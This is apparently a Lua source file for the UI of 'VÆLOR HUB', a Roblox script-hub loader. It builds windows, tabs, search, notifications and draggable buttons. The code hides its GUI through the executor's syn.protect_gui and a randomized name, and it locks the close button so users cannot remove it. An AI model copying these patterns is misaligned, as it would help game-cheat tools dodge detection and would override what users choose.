function Window:_MakeDraggable(handle, target, onClick)
	local dragging, moved = false, false
	local dragInput, dragStart, startPosition

	self.Maid:Add(handle.InputBegan:Connect(function(input)
		if isPointerInput(input) then
			dragging, moved = true, false
			dragInput = input
			dragStart = input.Position
			startPosition = target.Position
		end
	end))

	self.Maid:Add(UserInputService.InputChanged:Connect(function(input)
		if not dragging then
			return
		end
		local inputType = input.UserInputType
		local valid = inputType == Enum.UserInputType.MouseMovement
			or (inputType == Enum.UserInputType.Touch and input == dragInput)
		if not valid then
			return
		end
		local delta = input.Position - dragStart
		if not moved and delta.Magnitude < DRAG_THRESHOLD then
			return
		end
		moved = true
		self:_PlaceDragged(target, startPosition, delta)
	end))

	self.Maid:Add(UserInputService.InputEnded:Connect(function(input)
		if not dragging then
			return
		end
		local inputType = input.UserInputType
		if inputType == Enum.UserInputType.MouseButton1 or (inputType == Enum.UserInputType.Touch and input == dragInput) then
			dragging = false
			if not moved and onClick then
				onClick()
			end
		end
	end))
end

-- Main interface construction --------------------------------------------------------------------
function Window:_BuildGui()
	local theme = self.Theme

	local gui = create("ScreenGui", {
		Name = "LoaderGUI_" .. tostring(math.random(100000, 999999)),
		ResetOnSpawn = false,
		IgnoreGuiInset = true,
		ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
		DisplayOrder = 999,
	})
	pcall(function()
		if syn and syn.protect_gui then
			syn.protect_gui(gui)
		end
	end)
	gui.Parent = resolveGuiParent()
	self.Gui = gui
	self.Maid:Add(gui.Destroying:Connect(function()
		self:Destroy()
	end))

	local camera = workspace.CurrentCamera
	local viewport = camera and camera.ViewportSize or Vector2.new(1280, 720)

	local main = create("Frame", {
		Name = "Main",
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromScale(0.5, 0.5),
		Size = self.Size,
		BackgroundColor3 = theme.Background,
		BorderSizePixel = 0,
		ClipsDescendants = true,
		Active = true,
		Parent = gui,
	})
	addCorner(main, MAIN_RADIUS)
	create("UISizeConstraint", { MaxSize = Vector2.new(viewport.X - 16, viewport.Y - 16), Parent = main })
	self:_AddAnimatedStroke(main, 2, 0)
	self.Main = main
	self.MainScale = create("UIScale", { Scale = 0.9 * self.UserScale, Parent = main })
	self:Tween(self.MainScale, TI.Back, { Scale = self.UserScale })
end

function Window:_BuildTopbar()
	local theme = self.Theme

	local topbar = create("Frame", {
		Name = "Topbar",
		Size = UDim2.new(1, 0, 0, TOPBAR_HEIGHT),
		BackgroundColor3 = theme.Surface,
		BorderSizePixel = 0,
		Parent = self.Main,
	})
	addCorner(topbar, MAIN_RADIUS)
	create("Frame", {
		Name = "Fill",
		Position = UDim2.new(0, 0, 1, -MAIN_RADIUS),
		Size = UDim2.new(1, 0, 0, MAIN_RADIUS),
		BackgroundColor3 = theme.Surface,
		BorderSizePixel = 0,
		Parent = topbar,
	})
	create("Frame", {
		Name = "Divider",
		Position = UDim2.new(0, 0, 0, TOPBAR_HEIGHT),
		Size = UDim2.new(1, 0, 0, 1),
		BackgroundColor3 = theme.AccentDark,
		BackgroundTransparency = 0.3,
		BorderSizePixel = 0,
		Parent = self.Main,
	})

	local accentBar = create("Frame", {
		Name = "AccentBar",
		AnchorPoint = Vector2.new(0, 0.5),
		Position = UDim2.new(0, 10, 0.5, 0),
		Size = UDim2.fromOffset(3, 14),
		BackgroundColor3 = theme.Accent,
		BorderSizePixel = 0,
		Parent = topbar,
	})
	addCorner(accentBar, 2)

	self.TitleLabel = create("TextLabel", {
		Name = "Title",
		Position = UDim2.fromOffset(20, 0),
		Size = UDim2.new(1, -90, 1, 0),
		BackgroundTransparency = 1,
		Text = self.Name,
		TextColor3 = theme.Text,
		Font = Enum.Font.GothamBold,
		TextSize = 14,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextTruncate = Enum.TextTruncate.AtEnd,
		Parent = topbar,
	})

	local function makeTopButton(text, rightOffset, hoverColor)
		local button = create("TextButton", {
			Name = text .. "Button",
			AnchorPoint = Vector2.new(1, 0.5),
			Position = UDim2.new(1, rightOffset, 0.5, 0),
			Size = UDim2.fromOffset(26, 22),
			BackgroundColor3 = theme.SurfaceLight,
			AutoButtonColor = false,
			Text = text,
			TextColor3 = theme.Text,
			Font = Enum.Font.GothamBold,
			TextSize = 14,
			BorderSizePixel = 0,
			Parent = topbar,
		})
		addCorner(button, 6)
		self:_AddButtonFx(button, theme.SurfaceLight, hoverColor)
		return button
	end

	local minimizeButton = makeTopButton("-", -42, theme.AccentDark)
	local closeButton = makeTopButton("X", -10, theme.Accent)

	self.Maid:Add(minimizeButton.Activated:Connect(function()
		self:Minimize()
	end))
	self.Maid:Add(closeButton.Activated:Connect(function()
		-- the X button is locked: the hub UI cannot be removed by the user (use "-" to minimize)
		self:Notify({
			Title = "VÆLOR HUB",
			Content = "U DONT HAVE PERMISSION TO REMOVE IT",
			Type = "Warning",
			Duration = 3,
			Force = true,
		})
	end))

	self.Topbar = topbar
	self:_MakeDraggable(topbar, self.Main)
end

function Window:_BuildTabArea()
	local theme = self.Theme

	local strip = create("ScrollingFrame", {
		Name = "TabStrip",
		Position = UDim2.fromOffset(0, TOPBAR_HEIGHT + 1),
		Size = UDim2.new(1, 0, 0, TABBAR_HEIGHT),
		BackgroundTransparency = 1,
		BorderSizePixel = 0,
		ScrollBarThickness = 0,
		ScrollingDirection = Enum.ScrollingDirection.X,
		AutomaticCanvasSize = Enum.AutomaticSize.X,
		CanvasSize = UDim2.new(),
		Parent = self.Main,
	})
	create("UIListLayout", {
		FillDirection = Enum.FillDirection.Horizontal,
		SortOrder = Enum.SortOrder.LayoutOrder,
		VerticalAlignment = Enum.VerticalAlignment.Center,
		Padding = UDim.new(0, 6),
		Parent = strip,
	})
	addPadding(strip, 0, 8, 0, 8)
	self.TabStrip = strip

	local pagesOffset = TOPBAR_HEIGHT + 1 + TABBAR_HEIGHT
	self.Pages = create("Frame", {
		Name = "Pages",
		Position = UDim2.fromOffset(0, pagesOffset),
		Size = UDim2.new(1, 0, 1, -pagesOffset),
		BackgroundTransparency = 1,
		ClipsDescendants = true,
		Parent = self.Main,
	})
	self.EmptyLabel = create("TextLabel", {
		Name = "EmptyLabel",
		Size = UDim2.fromScale(1, 1),
		BackgroundTransparency = 1,
		Text = "No scripts available for this game.",
		TextColor3 = theme.SubText,
		Font = Enum.Font.Gotham,
		TextSize = 13,
		Visible = false,
		Parent = self.Pages,
	})
end

function Window:_BuildNotifications()
	self.NotifyHolder = create("Frame", {
		Name = "Notifications",
		AnchorPoint = Vector2.new(1, 0),
		Position = UDim2.new(1, -10, 0, 10),
		Size = UDim2.new(0, 250, 1, -20),
		BackgroundTransparency = 1,
		Parent = self.Gui,
	})
	create("UIListLayout", {
		SortOrder = Enum.SortOrder.LayoutOrder,
		Padding = UDim.new(0, 6),
		Parent = self.NotifyHolder,
	})
end

-- Loads a Roblox image asset into an ImageLabel. Tries rbxassetid:// first; if it does not load
-- (e.g. the ID is a Decal), tries the rbxthumb Asset thumbnail; if that fails too, calls onFail.
function Library.LoadAssetImage(label, assetId, onLoaded, onFail)
	local id = tostring(assetId):match("%d+")
	if not id then
		if onFail then onFail() end
		return
	end
	local tries = {
		"rbxassetid://" .. id,
		"rbxthumb://type=Asset&id=" .. id .. "&w=420&h=420",
	}
	-- [v8] Slow / mobile connections (and startup congestion from the hub's other HTTP calls) can take
	-- more than 5s to load a decal. Each URL now gets 3 tries of up to 10s before moving on, and a
	-- final failure is retried once more in the background instead of giving up forever.
	task.spawn(function()
		local function attemptAll()
			for _, url in ipairs(tries) do
				for attempt = 1, 3 do
					if not label.Parent then
						return false
					end
					label.Image = url
					-- The floating button is hidden (Visible = false, ImageTransparency = 1) while the hub is open,
					-- and Roblox does not draw / load hidden images, so IsLoaded alone never turned true.
					-- ContentProvider:PreloadAsync fetches the image even when it is hidden.
					local fetched = false
					task.spawn(function()
						pcall(function()
							game:GetService("ContentProvider"):PreloadAsync({ label }, function(_, status)
								if status == Enum.AssetFetchStatus.Success then
									fetched = true
								end
							end)
						end)
					end)
					local t0 = os.clock()
					while label.Parent and not (label.IsLoaded or fetched) and os.clock() - t0 < 10 do
						task.wait(0.2)
					end
					if label.Parent and (label.IsLoaded or fetched) then
						return true
					end
					if label.Parent then
						task.wait(1)
					end
				end
			end
			return false
		end

		if attemptAll() then
			if onLoaded then onLoaded() end
			return
		end

		-- One more patient background retry (e.g. after the initial load burst has settled) before
		-- actually calling onFail. This is what used to make the ADMIN PANEL button image "never" load.
		task.delay(15, function()
			if not label.Parent then
				return
			end
			if attemptAll() then
				if onLoaded then onLoaded() end
			elseif onFail then
				onFail()
			end
		end)
	end)
end

-- Owner / Admin user-card backgrounds. Each rank has its own image; the old shared banner stays as a
-- fallback (used only if the new image cannot load), so nothing is removed completely.
Library.CardBanners = {
	OWNER = "136549098812469",
	["CO OWNER"] = "105961565407285", -- CO OWNER banner (empty = uses the OWNER banner)
	ADMIN = "118163314953680",
}
Library.OldCardBanner = "125842557484337"
function Library.LoadCardBanner(banner, rank)
	if tostring(rank) == "CO OWNER" and tostring(Library.CardBanners["CO OWNER"] or "") == "" then
		rank = "OWNER" -- no separate CO OWNER banner set yet: use the OWNER background
	end
	local primary = Library.CardBanners[tostring(rank)] or Library.OldCardBanner
	Library.LoadAssetImage(banner, primary, nil, function()
		if primary ~= Library.OldCardBanner and banner.Parent then
			Library.LoadAssetImage(banner, Library.OldCardBanner, nil, function()
				banner:Destroy()
			end)
		else
			banner:Destroy()
		end
	end)
end

function Window:_BuildFloatingButton()
	local theme = self.Theme
	local initial = string.upper(string.sub(self.Name, 1, 1))
	if initial == "" then
		initial = "L"
	end

	local button = create("TextButton", {
		Name = "FloatingButton",
		Position = UDim2.fromOffset(20, 100),
		Size = UDim2.fromOffset(FLOAT_SIZE, FLOAT_SIZE),
		BackgroundColor3 = theme.Surface,
		AutoButtonColor = false,
		Active = true,
		Text = initial,
		TextColor3 = theme.AccentLight,
		Font = Enum.Font.GothamBold,
		TextSize = 20,
		BorderSizePixel = 0,
		Visible = false,
		Parent = self.Gui,
	})
	addCorner(button, UDim.new(1, 0))
	self:_AddAnimatedStroke(button, 2, 0)

	-- Hub's mini floating button: shows the letter first (never blank), then swaps in the logo
	-- once the Discord picture has loaded (set by the Info tab).
	if self.Name ~= "ADMIN PANEL" then
		local logo = create("ImageLabel", {
			Name = "Logo",
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromScale(0.5, 0.5),
			Size = UDim2.new(1, -8, 1, -8),
			BackgroundTransparency = 1,
			Image = "",
			ImageTransparency = 1,
			ScaleType = Enum.ScaleType.Crop,
			ZIndex = button.ZIndex + 1,
			Parent = button,
		})
		addCorner(logo, UDim.new(1, 0))
		-- VÆLOR HUB floating button picture (asset 86136360691313). The letter stays visible until the
		-- image has really loaded (never blank); LoadAssetImage also handles Decal IDs via the thumbnail.
		Library.LoadAssetImage(logo, "86136360691313", function()
			if logo.Parent then
				logo.ImageTransparency = 0
				button.Text = ""
			end
		end, function()
			logo:Destroy()
		end)
	end

	-- ADMIN PANEL floating button: custom image
	if self.Name == "ADMIN PANEL" then
		-- the letter stays visible until the image really loads (never blank)
		local adminLogo = create("ImageLabel", {
			Name = "Logo",
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromScale(0.5, 0.5),
			Size = UDim2.new(1, -8, 1, -8),
			BackgroundTransparency = 1,
			Image = "",
			ImageTransparency = 1,
			ScaleType = Enum.ScaleType.Crop,
			ZIndex = button.ZIndex + 1,
			Parent = button,
		})
		addCorner(adminLogo, UDim.new(1, 0))
		local function logoShown()
			adminLogo.ImageTransparency = 0
			button.Text = ""
		end
		-- ADMIN PANEL button image (tries rbxassetid, then the asset thumbnail; the letter stays if both fail)
		Library.LoadAssetImage(adminLogo, "127730716268108", logoShown, function()
			adminLogo:Destroy()
		end)
	end

	self.Floating = button
	self.FloatingFx = self:_AddButtonFx(button, theme.Surface, theme.SurfaceLight)
	self:_MakeDraggable(button, button, function()
		self:Restore()
	end)
end

--==================================================================================================
-- Minimize / Restore / Close / Destroy
--==================================================================================================
function Window:Minimize()
	if self._destroyed or self.State.Minimized then
		return
	end
	if self.State.PopupOpen then
		self:_ClosePopup(true)
	end
	self.State.Minimized = true

	if not self._floatPlaced then
		self._floatPlaced = true
		-- first time: horizontally centered, a little above the middle of the screen
		-- (you can still drag it anywhere afterwards)
		local viewport = self.Gui.AbsoluteSize
		if viewport.X <= 0 or viewport.Y <= 0 then
			local cam = workspace.CurrentCamera
			viewport = cam and cam.ViewportSize or Vector2.new(800, 600)
		end
		local x = viewport.X / 2 - FLOAT_SIZE / 2
		local y = viewport.Y / 2 - FLOAT_SIZE / 2 - math.max(110, viewport.Y * 0.22) -- a bit above the center
		if self.Name == "ADMIN PANEL" then
			x += FLOAT_SIZE + 12 -- next to the hub button, not on top of it
		end
		x = math.clamp(x, 0, math.max(viewport.X - FLOAT_SIZE, 0))
		y = math.clamp(y, 0, math.max(viewport.Y - FLOAT_SIZE, 0))
		self.Floating.Position = UDim2.fromOffset(x, y)
	end

	self.Main.Visible = false
	self.Floating.Visible = true
	self.FloatingFx.Scale.Scale = 0
	self:Tween(self.FloatingFx.Scale, TI.Back, { Scale = 1 })
end

function Window:Restore()
	if self._destroyed or not self.State.Minimized then
		return
	end
	self.State.Minimized = false
	self.Floating.Visible = false
	self.MainScale.Scale = 0.9 * self.UserScale
	self.Main.Visible = true
	self:Tween(self.MainScale, TI.Back, { Scale = self.UserScale })
end

function Window:IsMinimized()
	return self.State.Minimized
end

function Window:_ClosePopup(instant)
	local data = self.Popup
	if not data then
		return
	end
	self.Popup = nil
	self.State.PopupOpen = false

	local function finish()
		data.Maid:Clean()
		if data.Overlay then
			data.Overlay:Destroy()
		end
	end

	if instant or self._destroyed then
		finish()
		return
	end

	self:Tween(data.Overlay, TI.Fast, { BackgroundTransparency = 1 })
	self:Tween(data.Scale, TI.Fast, { Scale = 0.85 })
	task.delay(0.16, function()
		if not self._destroyed then
			finish()
		end
	end)
end

function Window:ShowClosePopup()
	if self._destroyed or self.State.PopupOpen then
		return
	end
	self.State.PopupOpen = true
	local theme = self.Theme

	local popupMaid = Maid.new()
	self.Maid:Add(popupMaid)

	-- Semi-transparent frame the size of the main GUI: blocks any interaction behind it
	local overlay = create("TextButton", {
		Name = "PopupOverlay",
		Size = UDim2.fromScale(1, 1),
		BackgroundColor3 = Color3.new(0, 0, 0),
		BackgroundTransparency = 1,
		AutoButtonColor = false,
		Active = true,
		Text = "",
		BorderSizePixel = 0,
		ZIndex = 100,
		Parent = self.Main,
	})
	addCorner(overlay, MAIN_RADIUS)
	self:Tween(overlay, TI.Medium, { BackgroundTransparency = 0.45 })

	local popup = create("Frame", {
		Name = "Popup",
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.new(0.74, 0, 0, 124),
		BackgroundColor3 = theme.Surface,
		BorderSizePixel = 0,
		Parent = overlay,
	})
	addCorner(popup, 10)
	self:_AddAnimatedStroke(popup, 1.5, 0)
	local scale = create("UIScale", { Scale = 0.8, Parent = popup })
	self:Tween(scale, TI.Back, { Scale = 1 })

	create("TextLabel", {
		Name = "Message",
		Position = UDim2.fromOffset(12, 12),
		Size = UDim2.new(1, -24, 0, 40),
		BackgroundTransparency = 1,
		Text = "Do you really want to close the Loader?",
		TextColor3 = theme.Text,
		Font = Enum.Font.GothamBold,
		TextSize = 14,
		TextWrapped = true,
		Parent = popup,
	})
	create("TextLabel", {
		Name = "Hint",
		Position = UDim2.fromOffset(12, 50),
		Size = UDim2.new(1, -24, 0, 16),
		BackgroundTransparency = 1,
		Text = "All resources will be removed.",
		TextColor3 = theme.SubText,
		Font = Enum.Font.Gotham,
		TextSize = 11,
		Parent = popup,
	})

	local function makeButton(text, position, base, hover)
		local button = create("TextButton", {
			Position = position,
			Size = UDim2.new(0.5, -15, 0, 32),
			BackgroundColor3 = base,
			AutoButtonColor = false,
			Text = text,
			TextColor3 = theme.Text,
			Font = Enum.Font.GothamBold,
			TextSize = 13,
			BorderSizePixel = 0,
			Parent = popup,
		})
		addCorner(button, 8)
		self:_AddButtonFx(button, base, hover, popupMaid)
		return button
	end

	local confirmButton = makeButton("Close", UDim2.new(0, 10, 1, -42), theme.Accent, theme.AccentLight)
	local cancelButton = makeButton("Cancel", UDim2.new(0.5, 5, 1, -42), theme.SurfaceLight, theme.AccentDark)

	popupMaid:Add(confirmButton.Activated:Connect(function()
		if self.State.PopupOpen then
			self:Destroy()
		end
	end))
	popupMaid:Add(cancelButton.Activated:Connect(function()
		if self.State.PopupOpen then
			self:_ClosePopup(false)
		end
	end))

	self.Popup = { Overlay = overlay, Maid = popupMaid, Scale = scale }
end

function Window:Close()
	self:Notify({
		Title = "VÆLOR HUB",
		Content = "U DONT HAVE PERMISSION TO REMOVE IT",
		Type = "Warning",
		Duration = 3,
		Force = true,
	})
end

function Window:Destroy()
	if self._destroyed then
		return
	end
	self._destroyed = true
	self.State.PopupOpen = false

	for tween in pairs(self.Tweens) do
		pcall(function()
			tween:Cancel()
		end)
	end
	self.Tweens = {}

	self.Maid:Destroy() -- disconnects all events and runs registered cleanups

	local gui = self.Gui
	if gui then
		pcall(function()
			gui:Destroy()
		end)
	end

	local env = getEnv()
	if env[INSTANCE_KEY .. self.Name] == self then
		env[INSTANCE_KEY .. self.Name] = nil
	end

	self.Gradients = {}
	self.Tabs = {}
	self.GameList = {}
	self.SelectedTab = nil
	self.Popup = nil
end

function Window:AddCleanup(item)
	return self.Maid:Add(item)
end

function Window:SetTitle(text)
	self.Name = tostring(text)
	if self.TitleLabel then
		self.TitleLabel.Text = self.Name
	end
end

function Window:SetUIScale(value)
	value = math.clamp(tonumber(value) or 1, 0.5, 1.5)
	self.UserScale = value
	if self.MainScale and not self._destroyed then
		self:Tween(self.MainScale, TI.Medium, { Scale = value })
	end
end

-- Activity log (shown in the Logs tab). kind = Info | Success | Warning | Error
function Window:Log(message, kind)
	if self._destroyed then
		return
	end
	local entry = { Time = os.date("%H:%M:%S"), Text = tostring(message), Kind = kind or "Info" }
	table.insert(self.Logs, entry)
	if #self.Logs > MAX_LOGS then
		table.remove(self.Logs, 1)
	end
	for _, listener in ipairs(self._logListeners) do
		pcall(listener, entry)
	end
end

function Window:OnLog(listener)
	table.insert(self._logListeners, listener)
end

function Window:ClearLogs()
	self.Logs = {}
end

function Window:FindTabByKey(key)
	for _, tab in ipairs(self.Tabs) do
		if tab:GetKey() == key then
			return tab
		end
	end
	return nil
end

--==================================================================================================
-- Notifications
--==================================================================================================
function Window:Notify(options)
	if self._destroyed then
		return
	end
	if type(options) == "string" then
		options = { Content = options }
	end
	options = options or {}

	local kind = options.Type or "Info"
	if not Config:Get("notifications", true) and not options.Force and (kind == "Info" or kind == "Success") then
		return
	end

	local theme = self.Theme
	local colors = { Success = theme.Success, Error = theme.Error, Warning = theme.Warning, Info = theme.AccentLight }
	local color = colors[options.Type or "Info"] or theme.AccentLight

	self._notifyCounter += 1
	local wrapper = create("Frame", {
		Name = "Notification",
		BackgroundTransparency = 1,
		Size = UDim2.new(1, 0, 0, 0),
		AutomaticSize = Enum.AutomaticSize.Y,
		LayoutOrder = self._notifyCounter,
		Parent = self.NotifyHolder,
	})
	local card = create("Frame", {
		Name = "Card",
		Position = UDim2.new(1.2, 0, 0, 0),
		Size = UDim2.new(1, 0, 0, 0),
		AutomaticSize = Enum.AutomaticSize.Y,
		BackgroundColor3 = theme.Surface,
		BorderSizePixel = 0,
		Active = true,
		Parent = wrapper,
	})
	addCorner(card, 8)
	addStroke(card, color, 1.5, 0)
	addPadding(card, 8, 10, 8, 10)
	create("UIListLayout", { SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 2), Parent = card })

	local function addText(order, text, font, size, textColor)
		create("TextLabel", {
			LayoutOrder = order,
			Size = UDim2.new(1, 0, 0, 0),
			AutomaticSize = Enum.AutomaticSize.Y,
			BackgroundTransparency = 1,
			Text = tostring(text),
			TextColor3 = textColor,
			Font = font,
			TextSize = size,
			TextWrapped = true,
			TextXAlignment = Enum.TextXAlignment.Left,
			Parent = card,
		})
	end
	if options.Title then
		addText(1, options.Title, Enum.Font.GothamBold, 13, color)
	end
	if options.Content then
		addText(2, options.Content, Enum.Font.Gotham, 12, theme.Text)
	end

	local dismissed = false
	local function dismiss()
		if dismissed or self._destroyed then
			return
		end
		dismissed = true
		for index, fn in ipairs(self._notifications) do
			if fn == dismiss then
				table.remove(self._notifications, index)
				break
			end
		end
		self:Tween(card, TI.Medium, { Position = UDim2.new(1.2, 0, 0, 0) })
		task.delay(0.3, function()
			wrapper:Destroy()
		end)
	end

	table.insert(self._notifications, dismiss)
	if #self._notifications > MAX_NOTIFICATIONS then
		self._notifications[1]()
	end

	self.Maid:Add(card.InputBegan:Connect(function(input)
		if isPointerInput(input) then
			dismiss()
		end
	end))
	self:Tween(card, TI.Medium, { Position = UDim2.new(0, 0, 0, 0) })
	task.delay(options.Duration or 4, dismiss)

	return dismiss
end

--==================================================================================================
-- Tab system
--==================================================================================================
function Tab:_EvaluateCompat()
	return self.Universal or self.Id == game.PlaceId
end

function Tab:SetName(name)
	self.Name = tostring(name)
	if self.Button then
		self.Button.Text = self.Name
	end
end

function Tab:_ApplySelection(selected)
	local theme = self.Window.Theme
	local fx = self._fx
	fx.Base = selected and theme.Accent or theme.SurfaceLight
	fx.Hover = selected and theme.AccentLight or theme.AccentDark
	fx.Refresh()
	self.Window:Tween(self.Button, TI.Fast, { TextColor3 = selected and theme.Text or theme.SubText })
end

-- Creates a standard row (used by components): rounded corners + animated border on hover
function Tab:_CreateRow(height)
	local window = self.Window
	local theme = window.Theme
	self._rowCount += 1

	local row = create("Frame", {
		Name = "Row",
		Size = UDim2.new(1, 0, 0, height),
		BackgroundColor3 = theme.Surface,
		BorderSizePixel = 0,
		LayoutOrder = self._rowCount,
		Parent = self.Page,
	})
	addCorner(row, 8)
	local stroke = window:_AddAnimatedStroke(row, 1.2, 0.75)

	window.Maid:Add(row.MouseEnter:Connect(function()
		window:Tween(stroke, TI.Fast, { Transparency = 0.05 })
	end))
	window.Maid:Add(row.MouseLeave:Connect(function()
		window:Tween(stroke, TI.Fast, { Transparency = 0.75 })
	end))

	return row, stroke
end

function Tab:GetKey()
	return self.Id and ("id:" .. tostring(self.Id)) or self.Name
end

-- Search index: components register their row + searchable text. Rows flagged hideOnSearch
-- (section headers, labels) are hidden while a query is active.
function Tab:_Index(row, text, hideOnSearch)
	table.insert(self._indexed, { Row = row, Text = string.lower(text or ""), HideOnSearch = hideOnSearch == true })
	if self._search and self._search ~= "" then
		self:_ApplySearch()
	end
end

function Tab:_ApplySearch()
	local query = string.lower(self._search or "")
	local matches = 0
	for _, entry in ipairs(self._indexed) do
		local visible
		if query == "" then
			visible = true
		elseif entry.HideOnSearch then
			visible = false
		else
			visible = string.find(entry.Text, query, 1, true) ~= nil
			if visible then
				matches += 1
			end
		end
		entry.Row.Visible = visible
	end
	if self._noResults then
		self._noResults.Visible = query ~= "" and matches == 0
	end
end

function Tab:_EnableSearch()
	local window = self.Window
	local theme = window.Theme

	local bar = create("Frame", {
		Name = "SearchBar",
		Size = UDim2.new(1, 0, 0, 32),
		BackgroundColor3 = theme.Surface,
		BorderSizePixel = 0,
		LayoutOrder = -10000,
		Parent = self.Page,
	})
	addCorner(bar, 8)
	local stroke = addStroke(bar, theme.AccentDark, 1.2, 0.3)

	local box = create("TextBox", {
		Name = "Input",
		Position = UDim2.fromOffset(12, 0),
		Size = UDim2.new(1, -44, 1, 0),
		BackgroundTransparency = 1,
		Text = "",
		PlaceholderText = "Search scripts...",
		PlaceholderColor3 = theme.SubText,
		TextColor3 = theme.Text,
		Font = Enum.Font.Gotham,
		TextSize = 12,
		TextXAlignment = Enum.TextXAlignment.Left,
		ClearTextOnFocus = false,
		Parent = bar,
	})
	local clear = create("TextButton", {
		Name = "Clear",
		AnchorPoint = Vector2.new(1, 0.5),
		Position = UDim2.new(1, -6, 0.5, 0),
		Size = UDim2.fromOffset(24, 22),
		BackgroundColor3 = theme.SurfaceLight,
		AutoButtonColor = false,
		Text = "X",
		TextColor3 = theme.Text,
		Font = Enum.Font.GothamBold,
		TextSize = 11,
		BorderSizePixel = 0,
		Visible = false,
		Parent = bar,
	})
	addCorner(clear, 6)
	window:_AddButtonFx(clear, theme.SurfaceLight, theme.AccentDark)

	self._noResults = create("TextLabel", {
		Name = "NoResults",
		LayoutOrder = -9999,
		Size = UDim2.new(1, 0, 0, 24),
		BackgroundTransparency = 1,
		Text = "No scripts match your search.",
		TextColor3 = theme.SubText,
		Font = Enum.Font.Gotham,
		TextSize = 12,
		Visible = false,
		Parent = self.Page,
	})

	window.Maid:Add(box:GetPropertyChangedSignal("Text"):Connect(function()
		self._search = box.Text
		clear.Visible = box.Text ~= ""
		self:_ApplySearch()
	end))
	window.Maid:Add(box.Focused:Connect(function()
		window:Tween(stroke, TI.Fast, { Color = theme.Accent })
	end))
	window.Maid:Add(box.FocusLost:Connect(function()
		window:Tween(stroke, TI.Fast, { Color = theme.AccentDark })
	end))
	window.Maid:Add(clear.Activated:Connect(function()
		box.Text = ""
	end))

	self.SearchBox = box
end

function Window:CreateTab(identifier, options)
	if self._destroyed then
		error("[Library] The window has already been destroyed.", 2)
	end
	options = options or {}
	local isId = type(identifier) == "number"
	if not isId and type(identifier) ~= "string" then
		error("[Library] CreateTab expects a number (game ID) or a string (universal name).", 2)
	end

	-- Avoids duplicate tabs
	for _, existing in ipairs(self.Tabs) do
		if (isId and existing.Id == identifier) or (not isId and not existing.Id and existing.Name == identifier) then
			return existing
		end
	end

	local theme = self.Theme
	self._tabCounter += 1

	local tab = setmetatable({
		Window = self,
		Id = isId and identifier or nil,
		Universal = not isId,
		Internal = options.Internal == true,
		Name = isId and (options.Name or "Loading...") or identifier,
		Elements = {},
		_rowCount = 0,
		_indexed = {},
		_order = options.Internal and 9999 or self._tabCounter,
	}, Tab)
	tab.Compatible = tab:_EvaluateCompat()

	tab.Page = create("ScrollingFrame", {
		Name = "Page_" .. tostring(identifier),
		Size = UDim2.fromScale(1, 1),
		BackgroundTransparency = 1,
		BorderSizePixel = 0,
		ScrollBarThickness = 3,
		ScrollBarImageColor3 = theme.Accent,
		CanvasSize = UDim2.new(),
		AutomaticCanvasSize = Enum.AutomaticSize.Y,
		ScrollingDirection = Enum.ScrollingDirection.Y,
		Visible = false,
		Parent = self.Pages,
	})
	create("UIListLayout", { SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 6), Parent = tab.Page })
	addPadding(tab.Page, 4, 10, 8, 8)

	tab.Button = create("TextButton", {
		Name = "Tab_" .. tostring(identifier),
		Size = UDim2.new(0, 0, 0, 24),
		AutomaticSize = Enum.AutomaticSize.X,
		BackgroundColor3 = theme.SurfaceLight,
		AutoButtonColor = false,
		Text = tab.Name,
		TextColor3 = theme.SubText,
		Font = Enum.Font.GothamMedium,
		TextSize = 12,
		BorderSizePixel = 0,
		LayoutOrder = tab._order,
		Visible = false,
		Parent = self.TabStrip,
	})
	addCorner(tab.Button, 6)
	addPadding(tab.Button, 0, 10, 0, 10)
	tab._fx = self:_AddButtonFx(tab.Button, theme.SurfaceLight, theme.AccentDark)

	self.Maid:Add(tab.Button.Activated:Connect(function()
		self:SelectTab(tab, true)
	end))

	table.insert(self.Tabs, tab)

	if options.Search then
		tab:_EnableSearch()
	end

	if isId then
		self:_RegisterGame(identifier, options.Name)
		fetchGameInfo(identifier, function(info)
			if not self._destroyed and not options.Name then
				tab:SetName(info.Name)
			end
		end)
	end

	self:RefreshTabs()
	return tab
end

function Window:SelectTab(tab, byUser)
	if self._destroyed or not tab or not tab.Compatible then
		return
	end
	if byUser then
		self._userSelected = true
		Config:Set("lastTab", tab:GetKey())
	end
	if self.SelectedTab == tab then
		return
	end

	local previous = self.SelectedTab
	self.SelectedTab = tab
	if previous then
		previous.Page.Visible = false
		previous:_ApplySelection(false)
	end

	tab.Page.Position = UDim2.fromOffset(0, 10)
	tab.Page.Visible = true
	self:Tween(tab.Page, TI.Medium, { Position = UDim2.fromOffset(0, 0) })
	tab:_ApplySelection(true)
end

-- Re-evaluates compatibility of all tabs and updates the interface
function Window:RefreshTabs()
	if self._destroyed then
		return
	end

	local best, bestAny
	local visibleCount = 0

	for _, tab in ipairs(self.Tabs) do
		tab.Compatible = tab:_EvaluateCompat()
		tab.Button.Visible = tab.Compatible
		if not tab.Compatible then
			tab.Page.Visible = false
		else
			visibleCount += 1
			if not bestAny or tab._order < bestAny._order then
				bestAny = tab
			end
			if not tab.Internal and (not best or tab._order < best._order) then
				best = tab
			end
		end
	end

	self.EmptyLabel.Visible = visibleCount == 0

	local current = self.SelectedTab
	if current and not current.Compatible then
		self.SelectedTab = nil
		current = nil
	end

	if not current or not self._userSelected then
		local target = best or bestAny
		if target then
			self:SelectTab(target)
		end
	end
end

--==================================================================================================
-- Default tab: Game Support
--==================================================================================================
function Window:_SetupSupportTab(tab)
	local theme = self.Theme
	self.SupportTab = tab
	self.SupportHeader = create("TextLabel", {
		Name = "SupportHeader",
		LayoutOrder = -10,
		Size = UDim2.new(1, 0, 0, 18),
		BackgroundTransparency = 1,
		Text = "No game configured",
		TextColor3 = theme.SubText,
		Font = Enum.Font.GothamMedium,
		TextSize = 12,
		TextXAlignment = Enum.TextXAlignment.Left,
		Parent = tab.Page,
	})
end

function Window:_UpdateSupportHeader()
	if self.SupportHeader then
		local count = #self.GameList
		self.SupportHeader.Text = count == 0 and "No game configured" or ("Supported games: " .. count)
	end
end

function Window:_RegisterGame(placeId, nameOverride)
	if self.GamesById[placeId] then
		return
	end
